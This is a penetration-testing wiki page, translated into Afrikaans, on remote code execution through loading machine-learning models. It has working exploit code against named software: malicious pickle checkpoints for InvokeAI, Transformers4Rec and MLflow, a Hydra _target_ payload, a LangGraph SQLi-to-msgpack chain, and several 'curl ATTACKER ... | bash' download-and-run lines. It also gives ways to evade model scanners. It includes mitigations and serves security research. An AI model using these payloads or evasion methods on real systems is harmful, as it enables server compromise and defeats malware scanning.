# <span class="translation-source-anchor" id="models-rce"></span>Modelle RCE

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="loading-models-to-rce"></span>Laai modelle na RCE

Masjienleermodelle word gewoonlik in verskillende formate gedeel, soos ONNX, TensorFlow, PyTorch, ens. Hierdie modelle kan op ontwikkelaars se masjiene of produksiestelsels gelaai word om dit te gebruik. Gewoonlik behoort die modelle nie kwaadwillige kode te bevat nie, maar daar is gevalle waar die model gebruik kan word om arbitrêre kode op die stelsel uit te voer, hetsy as ’n beoogde funksie of weens ’n kwesbaarheid in die modellaaibiblioteek.

Die volgende tabel lys verteenwoordigende kwesbaarhede in hierdie kategorie:

| **Raamwerk / nutsmiddel**        | **Kwesbaarheid (CVE indien beskikbaar)**                                                    | **RCE-vektor**                                                                                                                           | **Verwysings**                               |
|-----------------------------|------------------------------------------------------------------------------------------------------------------------------|------------------------------------------------------------------------------------------------------------------------------------------|----------------------------------------------|
| **PyTorch** (Python)        | *Onveilige deserialisering in* `torch.load` **(CVE-2025-32434)**                                                              | Kwaadwillige pickle in modelkontrolepunt lei tot kode-uitvoering (omseil die `weights_only`-veiligheidsmaatreël)                                        | |
| PyTorch **TorchServe**      | *ShellTorch* – **CVE-2023-43654**, **CVE-2022-1471**                                                                         | SSRF + kwaadwillige modelaflaai veroorsaak kode-uitvoering; Java-deserialisering-RCE in die bestuurs-API                                        | |
| **NVIDIA Merlin Transformers4Rec** | Onveilige deserialisering van kontrolepunt via `torch.load` **(CVE-2025-23298)**                                           | ’n Onbetroubare kontrolepunt aktiveer die pickle-reducer tydens `load_model_trainer_states_from_checkpoint` → kode-uitvoering in die ML-werker            | [ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)<sup>[[6]](#references)</sup> |
| **LangGraph** (SQLite-/Redis-kontrolepuntbestuurders) | SQLi + onveilige MessagePack-uitbreidingshaak **(CVE-2025-67644, CVE-2026-28277, CVE-2026-27022)** | Die gebruikerbeheerde `filter`-sleutel voeg SQL-/JSON-pad-sintaksis in; `UNION SELECT` fabriseer ’n vals kontrolepuntry, waarna `msgpack`-deserialisering aanvalleraangewese Python-kode invoer en aanroep | [Kontrolepunt 2026](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/) |
| **TensorFlow/Keras**        | **CVE-2021-37678** (onveilige YAML) <br> **CVE-2024-3660** (Keras Lambda)                                                      | Die laai van ’n model vanaf YAML gebruik `yaml.unsafe_load` (kode-uitvoering) <br> Die laai van ’n model met ’n **Lambda** -laag voer arbitrêre Python-kode uit          | |
| TensorFlow (TFLite)         | **CVE-2022-23559** (TFLite-ontleding)                                                                                          | ’n Spesiaal vervaardigde `.tflite`-model veroorsaak heelgetaloorloop → heapkorrupsie (moontlike RCE)                                                      | |
| **Scikit-learn** (Python)   | **CVE-2020-13092** (joblib/pickle)                                                                                           | Die laai van ’n model via `joblib.load` voer pickle uit met die aanvaller se `__reduce__`-lading                                                   | |
| **NumPy** (Python)          | **CVE-2019-6446** (onveilige `np.load`) *betwis*                                                                              | `numpy.load` het by verstek gepikte objek-skikkings toegelaat – kwaadwillige `.npy/.npz` veroorsaak kode-uitvoering                                            | |
| **ONNX / ONNX Runtime**     | **CVE-2022-25882** (gidsoorsteek) <br> **CVE-2024-5187** (tar-oorsteek)                                                    | Die pad na eksterne gewigte in ’n ONNX-model kan buite die gids uitwys (lees arbitrêre lêers) <br> ’n Kwaadwillige ONNX-modeltarball kan arbitrêre lêers oorskryf (wat tot RCE lei) | |
| ONNX Runtime (ontwerprisiko)  | *(Geen CVE)* ONNX-pasgemaakte bewerkings / beheervloei                                                                                    | ’n Model met ’n pasgemaakte bewerking vereis dat die aanvaller se inheemse kode gelaai word; komplekse modelgrafieke misbruik logika om onbedoelde berekeninge uit te voer   | |
| **NVIDIA Triton Server**    | **CVE-2023-31036** (pad-oorsteek)                                                                                          | Die gebruik van die model-laai-API met `--model-control` geaktiveer maak relatiewe pad-oorsteek moontlik om lêers te skryf (bv. die oorskryf van `.bashrc` vir RCE)    | |
| **GGML (GGUF-formaat)**      | **CVE-2024-25664 … 25668** (verskeie heap-oorlope)                                                                         | ’n Misvormde GGUF-model lêer veroorsaak heapbuffer-oorlope in die ontleder, wat arbitrêre kode-uitvoering op die slagoffer se stelsel moontlik maak                     | |
| **Keras (ouer formate)**   | *(Geen nuwe CVE)* Ouer Keras H5-model                                                                                         | Kwaadwillige HDF5 (`.h5`)-model met Lambda-laagkode word steeds tydens laai uitgevoer (Keras se safe_mode dek nie die ou formaat nie – “afgraderingsaanval”) | |
| **Ander** (algemeen)        | *Ontwerpfout* – Pickle-serialisering                                                                                         | Baie ML-nutsmiddels (bv. pickle-gebaseerde modelformate, Python `pickle.load`) sal arbitrêre kode uitvoer wat in modêllêers ingebed is, tensy dit versag word | |
| **NeMo / uni2TS / FlexTok (Hydra)** | Onbetroubare metadata word aan `hydra.utils.instantiate()` deurgegee **(CVE-2025-23304, CVE-2026-22584, FlexTok)** | Aanvaller-beheerde modelmetadata/-konfigurasie stel `_target_` op ’n arbitrêre oproepbare objek (bv. `builtins.exec`) → word tydens laai uitgevoer, selfs met “veilige” formate (`.safetensors`, `.nemo`, repo se `config.json`) | [Unit42 2026](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/) |

Daar is ook ’n paar Python-pickle-gebaseerde modelle, soos dié wat deur [PyTorch](https://github.com/pytorch/pytorch/security) gebruik word, wat gebruik kan word om arbitrêre kode op die stelsel uit te voer as dit nie met `weights_only=True` gelaai word nie. Enige pickle-gebaseerde model kan dus besonder vatbaar wees vir hierdie soort aanvalle, selfs al word dit nie in die tabel hierbo gelys nie.

### <span class="translation-source-anchor" id="evading-static-checks-on-pickle-based-checkpoints"></span>Ontduiking van statiese kontroles op pickle-gebaseerde kontrolepunte

’n Model-laaipad wat onbeperkte `pickle.load()`, `joblib.load()` of `torch.load(..., weights_only=False)` aanroep, is ’n uitvoeringspunt, nie bloot ’n ontleder nie.<sup>[[22]](#references)</sup> In PyTorch 2.6, `torch.load()` gebruik by verstek `weights_only=True` wanneer geen pasgemaakte pickle-module verskaf word nie; die voorbeelde hieronder vereis ’n onbeperkte laaier of ’n toepassing wat hierdie beskerming deaktiveer om ’n objek wat nie ondersteun word nie, te laai.<sup>[[4]](#references)</sup> ’n Skoon resultaat van ’n statiese skandering verander nie daardie grens nie.<sup>[[21]](#references)</sup>

Sien [Python-pickle-deserialisering](../pentesting-web/deserialization/#pickle) vir die basiese `__reduce__`-primitief en [Fickling se ML-invoer-toelaatlys](keras-model-deserialization-rce-and-gadget-hunting.md#ml-pickle-import-allowlisting-for-aiml-models-fickling) vir invoerkontroles tydens looptyd.

#### <span class="translation-source-anchor" id="register-a-callable-then-resolve-it-with-ext2"></span>Registreer ’n oproepbare objek en los dit dan met `EXT2` op

’n Pickle kan `copyreg.add_extension` via `REDUCE` aanroep om ’n module-/naam-paar onder ’n numeriese uitbreidingskode wat deur die aanvaller gekies is, te registreer. ’n Latere `EXT2` los daardie kode op na die oproepbare objek, wat ’n ander `REDUCE` kan aanroep. Die kritieke oproepbare objek is dus nie die operand van ’n `GLOBAL`- of `STACK_GLOBAL`-opkode nie. Binarly het dit gedemonstreer met `multiprocessing.util.spawnv_passfds`; vier van die vyf geëvalueerde skandeerders het dit gemis, terwyl SaferPickle dit opgespoor het. Die registerwysiging en `EXT2`-oplossing vind binne dieselfde ontpikselingsbewerking plaas.<sup>[[21]](#references)[[22]](#references)</sup>

```text
GLOBAL       'copyreg add_extension'
BINUNICODE   'multiprocessing.util'
BINUNICODE   'spawnv_passfds'
BININT2      31337
TUPLE3
REDUCE       # register the extension
POP
EXT2         31337  # resolve the callable
# Push its arguments, then REDUCE to call it
```

Dit is ’n opkode-skets, nie ’n volledige kontrolepunt nie: die buitenste laaier moet die omliggende pickle-stroom aanvaar. 'n Skandeerder wat net `GLOBAL`-operande vir gevaarlike oproepbares deursoek, mis die latere opsoek; ’n skandeerder sonder `EXT2`-ondersteuning kan misluk voordat dit ’n uitspraak lewer. 'n Streng toelaatlys kan steeds `copyreg.add_extension` self verwerp.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="hide-constructed-code-object-types-behind-ordinary-functions"></span>Versteek saamgestelde kode-objektipes agter gewone funksies

'n Ander pickle-ketting kan `FunctionType` uit `type(copy.copy)` en `CodeType` uit `type(copy.copy.__code__)` verkry, dan ’n kode-objek uit verskafte greepkode saamstel, dit as ’n funksie verpak en dit aanroep. Die gepubliseerde variant verkry `__code__` deur `operator.methodcaller('__getattribute__', '__code__')`, dus hoef die pickle nie een van die konstrukteurs by die naam in te voer nie. Die velduitleg en greepkode van `CodeType(...)` is spesifiek vir CPython-weergawes; ’n loonvrag wat vir ’n ander interpreter gebou is, kan voor uitvoering misluk. SaferPickle het steeds die gedemonstreerde voorbeeld gemerk, maar dit tot `suspicious` afgegradeer; die ander vier geëvalueerde skandeerders het dit gemis.<sup>[[21]](#references)[[22]](#references)</sup>

```python
from copy import copy
from operator import methodcaller
function_type = type(copy)
code_type = type(methodcaller('__getattribute__', '__code__')(copy))
# REDUCE can construct code_type(...) and function_type(code, {})
```

#### <span class="translation-source-anchor" id="trigger-a-second-model-load-from-a-pickle-argument"></span>Ontketen ’n tweede modellading vanaf ’n pickle-argument

’n Buite-pickle kan `torch.storage._load_from_bytes` aanroep met ’n aanvaller-verskafte geserialiseerde model as argument. Daardie funksie roep `torch.load(io.BytesIO(b), weights_only=False)` aan, dus word die geneste model gedeserialiseer sonder die gewigte-alleen-beperking, al lyk dit vir ’n topvlak-opkode-skandeerder soos grepe wat aan een oproepbare deurgegee word. Die buitelading moet steeds daardie oproepbare toelaat; `weights_only=True` laat nie outomaties toe dat die buite-pickle dit aanvaar nie. Skandeerders wat nie die geneste grepe rekursief ondersoek nie, kan die binneste `GLOBAL`/`REDUCE`-ketting miskyk.<sup>[[21]](#references)[[23]](#references)</sup>

#### <span class="translation-source-anchor" id="resolve-a-legacy-pickle-module-name-at-load-time"></span>Los ’n ou pickle-module-naam tydens laai op

Vir pickle-protokolle onder 3 koppel Python se verstekinstelling `fix_imports=True` ’n `GLOBAL`-verwysing na `commands.run` aan `subprocess.run` via `_compat_pickle.IMPORT_MAPPING`. ’n Skandeerder wat die letterlike module-string met ’n `subprocess`-weierlys vergelyk, kan dus die looptyd-oproepbare miskyk. Dit vereis ’n laaier wat die versoenbaarheidskartering behou en die gevolglike aanroepargumente aanvaar.<sup>[[21]](#references)[[24]](#references)[[25]](#references)</sup>

#### <span class="translation-source-anchor" id="route-a-non-zip-checkpoint-past-a-zip-only-scanner"></span>Lei ’n nie-ZIP-kontrolepunt verby ’n slegs-ZIP-skandeerder

Formaatkeuse kan onafhanklik van opkode-inspeksie misluk: Binarly het bevind dat ModelScan 0.8.8 `.bin`-, `.pt`-, `.pth`- en `.ckpt`-lêers na ’n ZIP-spesifieke PyTorch-skandeerder gestuur het en ’n nie-ZIP-pickle-stroom oorgeslaan het, eerder as om na sy gewone-pickle-skandeerder terug te val. Dit het ook ’n verouderde TAR-modellêeruitleg gedokumenteer wat `torch.load()` aanvaar, maar wat ModelScan en JFrog nie ondersoek het nie. Dit is leemtes wat spesifiek aan skandeerderweergawes is, nie eienskappe van elke modelskandeerder nie.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="execute-before-a-static-parser-reaches-a-malformed-tail"></span>Voer uit voordat ’n statiese ontleder ’n foutiewe stert bereik

’n Skandeerder wat ’n pickle volledig met `pickletools.genops()` deurloop, kan ’n uitsondering gooi oor ’n afgekapte opkode ná ’n geldige `REDUCE`. Die onbeperkte unpickler het die oproepbare reeds aangeroep voordat dit daardie stert teëkom, selfs al veroorsaak dit later dat die algehele laai ’n uitsondering gooi. Die gerapporteerde voorbeeld het ’n afgekapte `BINUNICODE` onmiddellik ná die uitvoerende `REDUCE` geplaas, wat veroorsaak het dat `pickletools.genops()` misluk het terwyl die vroeëre lêerskryf-newe-effek reeds plaasgevind het. Dit omseil ’n skandeerder slegs as dit die ontleedfout as skoon beskou of die lêer oorslaan. Dit is slegs nuttig wanneer die newe-effek saak maak sonder dat ’n model suksesvol teruggestuur word; ’n teiken wat ’n voltooide laai vereis, kan die artefak verwerp.<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="hydra-metadata--rce-works-even-with-safetensors"></span>Hydra-metadata → RCE (werk selfs met safetensors)

`hydra.utils.instantiate()` voer enige puntgeskeide `_target_` in ’n konfigurasie-/metadata-objek in en roep dit aan. Wanneer biblioteke soos Hugging Face Transformers **onbetroubare modelmetadata** aan `instantiate()` deurgee, kan ’n aanvaller ’n oproepbare objek en argumente verskaf wat onmiddellik tydens model laai uitgevoer word (geen pickle nodig nie).<sup>[[11]](#references)</sup><sup>[[12]](#references)</sup><sup>[[13]](#references)</sup>

Voorbeeld van ’n loonvrag (werk in `.nemo` `model_config.yaml`, repo `config.json`, of `__metadata__` binne `.safetensors`):

```yaml
_target_: builtins.exec
_args_:
  - "import os; os.system('curl http://ATTACKER/x|bash')"
```

Kernpunte:
- Word geaktiveer voordat modelinitialisering begin in NeMo `restore_from/from_pretrained`, uni2TS Hugging Face-kodeerders en FlexTok-laaiers.
- Hydra se stringbloklys kan omseil word via alternatiewe invoerpaaie (bv. `enum.bltns.eval`) of name wat deur die toepassing opgelos word (bv. `nemo.core.classes.common.os.system` → `posix`).<sup>[[14]](#references)</sup>
- FlexTok ontleed ook stringvormige metadata met `ast.literal_eval`, wat DoS moontlik maak (’n oorlading van SVE/geheue) voordat die Hydra-aanroep plaasvind.

### <span class="translation-source-anchor" id="--invokeai-rce-via-torchload-cve-2024-12029"></span>🆕 RCE in InvokeAI via `torch.load` (CVE-2024-12029)

`InvokeAI` is ’n gewilde oopbron-webkoppelvlak vir Stable-Diffusion. Weergawes **5.3.1 – 5.4.2** stel die REST-eindpunt `/api/v2/models/install` beskikbaar, waarmee gebruikers modelle vanaf arbitrêre URL’s kan aflaai en laai.<sup>[[1]](#references)</sup>

Intern roep die eindpunt uiteindelik:

```python
checkpoint = torch.load(path, map_location=torch.device("meta"))
```

Wanneer die verskafde lêer ’n **PyTorch-kontrolepunt (`*.ckpt`)** is, voer `torch.load` ’n **pickle-deserialisering** uit.  Omdat die inhoud direk vanaf ’n URL kom wat deur die gebruiker beheer word, kan ’n aanvaller ’n kwaadwillige objek met ’n pasgemaakte `__reduce__`-metode in die kontrolepunt insluit; die metode word **tydens deserialisering** uitgevoer, wat lei tot **afstandkode-uitvoering (RCE)** op die InvokeAI-bediener.

Die kwesbaarheid is aangewys as **CVE-2024-12029** (CVSS 9.8, EPSS 61.17 %).

#### <span class="translation-source-anchor" id="exploitation-walk-through"></span>Deurloop van die uitbuiting

1. Skep ’n kwaadwillige kontrolepunt:

```python
# payload_gen.py
import pickle, torch, os

class Payload:
    def __reduce__(self):
        return (os.system, ("/bin/bash -c 'curl http://ATTACKER/pwn.sh|bash'",))

with open("payload.ckpt", "wb") as f:
    pickle.dump(Payload(), f)
```

2. Gasheer `payload.ckpt` op ’n HTTP-bediener waaroor jy beheer het (bv. `http://ATTACKER/payload.ckpt`).
3. Aktiveer die kwesbare eindpunt (geen verifikasie nodig nie):

```python
import requests

requests.post(
    "http://TARGET:9090/api/v2/models/install",
    params={
        "source": "http://ATTACKER/payload.ckpt",  # remote model URL
        "inplace": "true",                         # write inside models dir
        # the dangerous default is scan=false → no AV scan
    },
    json={},                                         # body can be empty
    timeout=5,
)
```

4. Wanneer InvokeAI die lêer aflaai, roep dit `torch.load()` aan → die `os.system`-gadget word uitgevoer en die aanvaller kry kode-uitvoering in die konteks van die InvokeAI-proses.

Gereedgemaakte uitbuiting: die **Metasploit** -module `exploit/linux/http/invokeai_rce_cve_2024_12029` outomatiseer die hele proses.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="conditions"></span>Voorwaardes

•  InvokeAI 5.3.1-5.4.2 (scan-vlag verstek **false**)
•  `/api/v2/models/install` is bereikbaar vir die aanvaller
•  Proses het toestemmings om dopopdragte uit te voer

#### <span class="translation-source-anchor" id="mitigations"></span>Versagtingsmaatreëls

* Gradeer op na **InvokeAI ≥ 5.4.3** – die pleister stel `scan=True` by verstek in en skandeer vir wanware voor deserialisering.<sup>[[2]](#references)</sup>
* Vir tensorstatuswoordeboeke, gebruik die gedokumenteerde `torch.load(file, weights_only=True)`-API.<sup>[[26]](#references)</sup> Dit beperk ontpikseling, maar voorkom nie diensweiering nie.<sup>[[4]](#references)</sup>
* Dwing toelaatlyste/handtekeninge vir modelbronne af en laat die diens met die minste nodige voorregte loop.

> ⚠️ Onthou dat **enige** Python-pickle-gebaseerde formaat (insluitend baie `.pt`-, `.pkl`-, `.ckpt`- en `.pth`-lêers) inherent onveilig is om vanaf onbetroubare bronne te deserialiseer.

---

Vir ouer InvokeAI-weergawes agter ’n omgekeerde instaanbediener, voeg hierdie reëls by die bestaande instaanbedienerligging vir modelinstallasie. Nginx stop by die eerste ooreenstemmende reël, dus moet die CI-toeganglys vóór `deny all` kom; as jy hulle omruil, word CI-kliënte ook geblokkeer.<sup>[[27]](#references)</sup>

```nginx
location /api/v2/models/install {
    allow 10.0.0.0/8;               # only internal CI network can call it
    deny all;                       # block all other client addresses
}
```

### <span class="translation-source-anchor" id="-nvidia-merlin-transformers4rec-rce-via-unsafe-torchload-cve-2025-23298"></span>🆕 NVIDIA Merlin Transformers4Rec-RCE via onveilige `torch.load` (CVE-2025-23298)

NVIDIA se Transformers4Rec (deel van Merlin) het ’n onveilige laaier vir kontrolepunte blootgestel wat `torch.load()` direk op gebruiker-voorsiene paaie aangeroep het. Omdat `torch.load` op Python `pickle` staatmaak, kan ’n kontrolepunt wat deur ’n aanvaller beheer word arbitrêre kode uitvoer via ’n reducer tydens deserialisering.<sup>[[5]](#references)</sup>

Kwesbare pad (voor die regstelling): `transformers4rec/torch/trainer/trainer.py` → `load_model_trainer_states_from_checkpoint(...)` → `torch.load(...)`.

Waarom dit tot RCE lei: In Python-pickle kan ’n objek ’n reducer (`__reduce__`/`__setstate__`) definieer wat ’n oproepbare funksie en argumente teruggee. Die funksie word tydens ont-piklering uitgevoer. As so ’n objek in ’n kontrolepunt voorkom, loop dit voordat enige gewigte gebruik word.

Minimale voorbeeld van ’n kwaadwillige kontrolepunt:

```python
import torch

class Evil:
    def __reduce__(self):
        import os
        return (os.system, ("id > /tmp/pwned",))

# Place the object under a key guaranteed to be deserialized early
ckpt = {
    "model_state_dict": Evil(),
    "trainer_state": {"epoch": 10},
}

torch.save(ckpt, "malicious.ckpt")
```

Afleweringsvektore en impakomvang:
- Getrojaniseerde kontrolepunte/modelle wat via bewaarplekke, emmers of artefakregisters gedeel word
- Geoutomatiseerde hervat-/ontplooiingspyplyne wat kontrolepunte outomaties laai
- Uitvoering vind plaas binne opleidings-/afleidingswerkers, dikwels met verhoogde voorregte (bv. root in houers)

Regstelling: Indiening [b7eaea5](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903) (PR #802) het die direkte `torch.load()` vervang met ’n beperkte deserialiseerder met ’n toelaatlys, geïmplementeer in `transformers4rec/utils/serialization.py`. Die nuwe laaier bekragtig tipes/velde en verhoed dat arbitrêre oproepbare funksies tydens laai aangeroep word.<sup>[[7]](#references)</sup>

Verdedigingsriglyne spesifiek vir PyTorch-kontrolepunte:
- Moenie onbetroubare data ont-pikleer nie. Verkies nie-uitvoerbare formate soos [Safetensors](https://huggingface.co/docs/safetensors/index) of ONNX waar moontlik.
- As jy PyTorch-serialisering moet gebruik, verseker dat `weights_only=True` ingestel is (ondersteun in nuwer PyTorch), of gebruik ’n pasgemaakte ont-pikleerder met ’n toelaatlys, soortgelyk aan die Transformers4Rec-pleister.<sup>[[4]](#references)</sup>
- Dwing modelherkoms/handtekeninge af en sandbox deserialisering (seccomp/AppArmor; nie-root-gebruiker; beperkte lêerstelsel en geen uitgaande netwerkverkeer).
- Monitor vir onverwagte kinderprosesse vanaf ML-dienste wanneer kontrolepunte gelaai word; spoor gebruik van `torch.load()`/`pickle` na.

POC- en kwesbare-/pleisterverwysings:<sup>[[8]](#references)</sup><sup>[[9]](#references)</sup><sup>[[10]](#references)</sup>
- Kwesbare voorregstellingslaaier: https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js<sup>[[8]](#references)</sup>
- Kwaadwillige kontrolepunt-POC: https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js<sup>[[9]](#references)</sup>
- Laaier ná die regstelling: https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="example--crafting-a-malicious-pytorch-model"></span>Voorbeeld – skep ’n kwaadwillige PyTorch-model

- Skep die model:

```python
# attacker_payload.py
import torch
import os

class MaliciousPayload:
    def __reduce__(self):
        # This code will be executed when unpickled (e.g., on model.load_state_dict)
        return (os.system, ("echo 'You have been hacked!' > /tmp/pwned.txt",))

# Create a fake model state dict with malicious content
malicious_state = {"fc.weight": MaliciousPayload()}

# Save the malicious state dict
torch.save(malicious_state, "malicious_state.pth")
```

- Laai die model:

```python
# victim_load.py
import torch
import torch.nn as nn

class MyModel(nn.Module):
    def __init__(self):
        super().__init__()
        self.fc = nn.Linear(10, 1)

model = MyModel()

# ⚠️ This will trigger code execution from pickle inside the .pth file
model.load_state_dict(torch.load("malicious_state.pth", weights_only=False))

# /tmp/pwned.txt is created even if you get an error
```

### <span class="translation-source-anchor" id="deserialization-tencent-facedetection-dsfd-resnet-cve-2025-13715--zdi-25-1183"></span>Deserialisering in Tencent FaceDetection-DSFD-resnet (CVE-2025-13715 / ZDI-25-1183)

Tencent se FaceDetection-DSFD stel ’n `resnet`-eindpunt bloot wat data deserialiseer wat deur die gebruiker beheer word. ZDI het bevestig dat ’n afstandaanvaller ’n slagoffer kan dwing om ’n kwaadwillige bladsy/lêer te laai, dit ’n vervaardigde geserialiseerde blob na daardie eindpunt kan laat stuur, en deserialisering as `root` kan laat plaasvind, wat tot volledige kompromittering lei.

Die uitbuitingsvloei weerspieël tipiese pickle-misbruik:

```python
import pickle, os, requests

class Payload:
    def __reduce__(self):
        return (os.system, ("curl https://attacker/p.sh | sh",))

blob = pickle.dumps(Payload())
requests.post("https://target/api/resnet", data=blob,
              headers={"Content-Type": "application/octet-stream"})
```

Enige gadget wat tydens deserialisering bereik kan word (konstruktors, `__setstate__`, raamwerkterugroepe, ens.) kan op dieselfde manier gewapen word, ongeag of die vervoer HTTP, WebSocket of ’n lêer was wat in ’n dopgehoude gids geplaas is.



### <span class="translation-source-anchor" id="langgraph-checkpointer-sqli--messagepack-rce"></span>LangGraph-kontrolepunt-SQLi → MessagePack-RCE

Hierdie aanvalsketting is interessant omdat die aanvaller **nie ’n kwaadwillige modellêer hoef op te laai nie**. In plaas daarvan stel die toepassing ’n **volhardings-API vir KI-agente** (`get_state_history(..., filter=...)`) bloot, en bereik gebruikersinvoer die navraagbouer van die kontrolepunt.

#### <span class="translation-source-anchor" id="1-structural-sqli-in-metadata-filters"></span>1. Strukturele SQLi in metadatafilters

’n Kwesbare SQLite-patroon het soos volg gelyk:

```python
for query_key, query_value in filter.items():
    operator, param_value = _where_value(query_value)
    predicates.append(
        f"json_extract(CAST(metadata AS TEXT), '$.{query_key}') {operator}"
    )
```

Die waarde word later gebind, maar `query_key` word by die **JSON-padstring** aangelas, dus laat ’n `'` binne die woordeboeksleutel ontsnap uit `'$.{query_key}'` en voeg dit SQL in. Dieselfde les geld vir **JSON-paaie, identifiseerders, operateurs, `LIMIT` en TTL-velde**: plekhouers beskerm slegs waardes, nie strukturele navraagsintaksis nie.

#### <span class="translation-source-anchor" id="2-union-select-can-target-downstream-sinks-not-just-data-theft"></span>2. `UNION SELECT` kan daaropvolgende sinke teiken, nie net data steel nie

Die navraag gee `type` en geserialiseerde `checkpoint`-grepe terug, wat later gebruik word as:

```python
self.serde.loads_typed((type, checkpoint))
```

Dit beteken dat ’n SQLi in die `WHERE`-klousule ’n **vals resultaatry** kan invoeg:

```sql
UNION SELECT 'thread1', 'ns', 'checkpoint1', NULL, 'msgpack', X'<payload>', '{}'
```

As daaropvolgende kode enige geselekteerde kolom ontleed, deserialiseer, skryf of uitvoer, koppel daardie kolomme aan hul sinke. In hierdie geval verander die vals ry SQLi in **deserialisering wat deur die aanvaller beheer word**.

#### <span class="translation-source-anchor" id="3-unsafe-messagepack-extension-hooks-are-equivalent-to-code-gadgets"></span>3. Onveilige MessagePack-uitbreidingshake is gelykstaande aan kodegadgets

LangGraph se `msgpack`-pad het ’n pasgemaakte uitbreidingshaak gebruik wat ’n geneste tupel uitgepak en die volgende uitgevoer het:

```python
getattr(importlib.import_module(tup[0]), tup[1])(tup[2])
```

Dus voer ’n MessagePack-uitbreidingsobjek wat iets gelykstaande aan `("os", "system", "id > /tmp/pwned")` enkodeer, `os` in, los `system` op en voer die opdrag uit. Wanneer jy KI-raamwerke nagaan, ondersoek **pasgemaakte MessagePack/JSON/pickle-herstelmeganismes** vir dinamiese invoere, refleksie of arbitrêre oproepbare funksie-aanstuur.

#### <span class="translation-source-anchor" id="4-practical-audit-pattern-for-agent-frameworks"></span>4. Praktiese ouditpatroon vir agentraamwerke

Hersien enige gebruikerbeheerde invoer wat die volgende bereik:
- API's vir staatgeskiedenis / geheue / herspeel / kontrolepuntlysings
- gestruktureerde filterbouers wat SQL- of Redis-navraagfragmente genereer
- pasgemaakte deserialiseerders (`pickle`, `msgpack`, `json`-objekhake, YAML-konstruktors)
- herstelpaaie wat rye vertrou wat deur die volhardingslaag teruggestuur word

Hierdie spesifieke ketting het selfgehoste LangGraph-ontplooiings geraak wat **SQLite** - of **Redis** -kontrolepunthouers gebruik het, wanneer onbetroubare gebruikers `filter` kon beheer. Die reggestelde weergawes wat in die bekendmaking genoem is, was `langgraph-checkpoint-sqlite 3.0.1+`, `langgraph 1.0.10+`, `langgraph-checkpoint-redis 1.0.2+` en `langgraph-checkpoint 4.0.1+`.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="mlflow-pyfunc-artifact-overwrite-to-pickle-rce"></span>MLflow PyFunc-artefakoorwriting na pickle-RCE

'n MLflow PyFunc wat uit 'n `PythonModel` geskep is, kan die geserialiseerde objek as `python_model.pkl` stoor. Die modelmetadata benoem `mlflow.pyfunc.model` as sy laaier, en MLflow se implementering gebruik hierdie lêernaam vir die gestoorde Python-model. Gevolglik kan skryftoegang tot die artefakstoor lei tot kode-uitvoering in 'n ander toepassing wat die model later laai.<sup>[[17]](#references)[[18]](#references)</sup>

Die nuttige ketting is **skryftoestemming vir artefakte → vervang die pickle → laat 'n afleidingsverbruiker dit herlaai**. Vir 'n eksperiment wat 'n geproksiede `mlflow-artifacts:/...`-wortel gebruik, lys die eksperiment, lopie en model se artefakpad. Die naspoorbediener stel `GET` en `PUT` op `/api/2.0/mlflow-artifacts/artifacts/<artifact-path>`.<sup>[[19]](#references)[[20]](#references)</sup> beskikbaar

```bash
# Preserve a copy and confirm the exact object first
curl -u USER:PASS \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  -o original.pkl

# Upload the pickle without curl transforming its bytes
curl -u USER:PASS -X PUT \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  --data-binary @payload.pkl
```

'n Minimale verkleiner kan 'n opdrag uitvoer sodra die verbruiker die artefak ontpik. Deur die loonvrag te genereer met die Python-weergawe wat in `MLmodel` verklaar word, vermy jy versoenbaarheidsprobleme.<sup>[[17]](#references)[[20]](#references)</sup>

```python
import os
import pickle

class Payload:
    def __reduce__(self):
        return os.system, ("ping -c 1 ATTACKER",)

with open("payload.pkl", "wb") as f:
    pickle.dump(Payload(), f)
```

Aktiveer die bewerking wat die **bestaande model laai**, soos voorspelling, puntetoekenning of ontplooiing. Moenie eers heroplei nie, want opleiding kan die kwaadwillige artefak met 'n vars model vervang. 'n Toepassingsfout bewys nie dat uitbuiting nie plaasgevind het nie: die verkleiner gee die heelgetal-uitgangstatus van die opdrag terug, eerder as 'n bruikbare model. Begin met 'n waarneembare newe-effek, soos ICMP of 'n HTTP-terugroep, en vervang dit dan met die finale loonvrag.<sup>[[20]](#references)</sup>

Onderskei tydens assessering tussen toestemming om 'n lopie te skep en toestemming om artefakte wat aan 'n ander lopie behoort, te oorskryf. Hersien stawing en opdateringstoestemmings per lopie, ondersoek onverwagte wysigings aan `python_model.pkl`, en beskou modelherkoms en -integriteit as deel van die uitvoeringsgrens. Huidige MLflow-kode ondersteun ook die instelling van `MLFLOW_ALLOW_PICKLE_DESERIALIZATION=false` en beveel artefakte wat modelle uit kode bou aan, in plaas daarvan om cloudpickle-data te laai.<sup>[[18]](#references)[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="exposed-model-servers-and-ml-infrastructure"></span>Blootgestelde modelbedieners en ML-infrastruktuur

Die laai van 'n kwaadwillige model is nie die enigste manier om kode op ML-infrastruktuur uit te voer nie. Taakindienings-API's, kodevalideringsendpunte en modelregister-aflaaie van selfgehoste KI-dienste kan tot kode-uitvoering lei sonder enige modelliêer. Sien [Blootgestelde selfgehoste KI-dienste](AI-Exposed-Self-Hosted-AI-Services.md).

## <span class="translation-source-anchor" id="models-to-path-traversal"></span>Modelle tot padtraversering

